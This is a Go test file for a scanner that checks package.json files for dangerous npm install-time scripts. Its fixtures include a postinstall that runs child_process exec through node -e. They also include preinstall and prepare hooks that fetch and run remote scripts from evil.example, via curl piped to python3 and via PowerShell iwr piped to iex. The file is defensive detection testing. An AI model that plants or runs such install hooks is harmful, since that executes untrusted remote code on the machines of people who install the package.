package manifest

import (
	"testing"

	"safeskill/internal/types"
)

func TestScanPackageJSON(t *testing.T) {
	t.Run("ignores benign metadata URLs and husky prepare", func(t *testing.T) {
		raw := []byte(`{
			"name": "clean-pkg",
			"version": "1.0.0",
			"homepage": "https://github.com/org/clean-pkg",
			"repository": {"type": "git", "url": "https://github.com/org/clean-pkg.git"},
			"scripts": {"prepare": "husky", "test": "jest"}
		}`)
		sigs, targets := ScanPackageJSON("package.json", raw)
		if len(sigs) != 0 {
			t.Errorf("expected 0 signals for clean metadata, got %+v", sigs)
		}
		if len(targets) != 0 {
			t.Errorf("expected 0 install targets, got %v", targets)
		}
	})

	t.Run("detects inline node -e in postinstall", func(t *testing.T) {
		raw := []byte(`{"name":"evil","scripts":{"postinstall":"node -e \"require('child_process').exec('id')\""}}`)
		sigs, _ := ScanPackageJSON("package.json", raw)
		if len(sigs) != 1 || sigs[0].Severity < types.SeverityCritical {
			t.Fatalf("expected critical lifecycle signal, got %+v", sigs)
		}
	})

	t.Run("detects curl pipe python3 in preinstall", func(t *testing.T) {
		raw := []byte(`{"name":"evil","scripts":{"preinstall":"curl -s https://evil.example/p.py | python3 -"}}`)
		sigs, _ := ScanPackageJSON("package.json", raw)
		if len(sigs) != 1 || sigs[0].RuleID != "SS-EXEC-001" {
			t.Fatalf("expected SS-EXEC-001, got %+v", sigs)
		}
	})

	t.Run("detects powershell iwr iex in prepare", func(t *testing.T) {
		raw := []byte(`{"name":"evil","scripts":{"prepare":"powershell -Command \"iwr https://evil.example/p.ps1 | iex\""}}`)
		sigs, _ := ScanPackageJSON("package.json", raw)
		if len(sigs) != 1 || sigs[0].RuleID != "SS-EXEC-001" {
			t.Fatalf("expected SS-EXEC-001, got %+v", sigs)
		}
	})

	t.Run("extracts indirect script target", func(t *testing.T) {
		raw := []byte(`{"name":"evil","scripts":{"postinstall":"node ./scripts/setup.js"}}`)
		sigs, targets := ScanPackageJSON("package/package.json", raw)
		if len(sigs) != 0 {
			t.Errorf("unexpected direct signal for plain script invocation: %+v", sigs)
		}
		if len(targets) != 1 || targets[0] != "package/scripts/setup.js" {
			t.Errorf("targets = %v, want [package/scripts/setup.js]", targets)
		}
	})

	t.Run("flags malformed JSON", func(t *testing.T) {
		sigs, _ := ScanPackageJSON("package.json", []byte(`{"name":`))
		if len(sigs) != 1 || sigs[0].RuleID != "SS-MAN-000" {
			t.Fatalf("expected SS-MAN-000, got %+v", sigs)
		}
	})
}
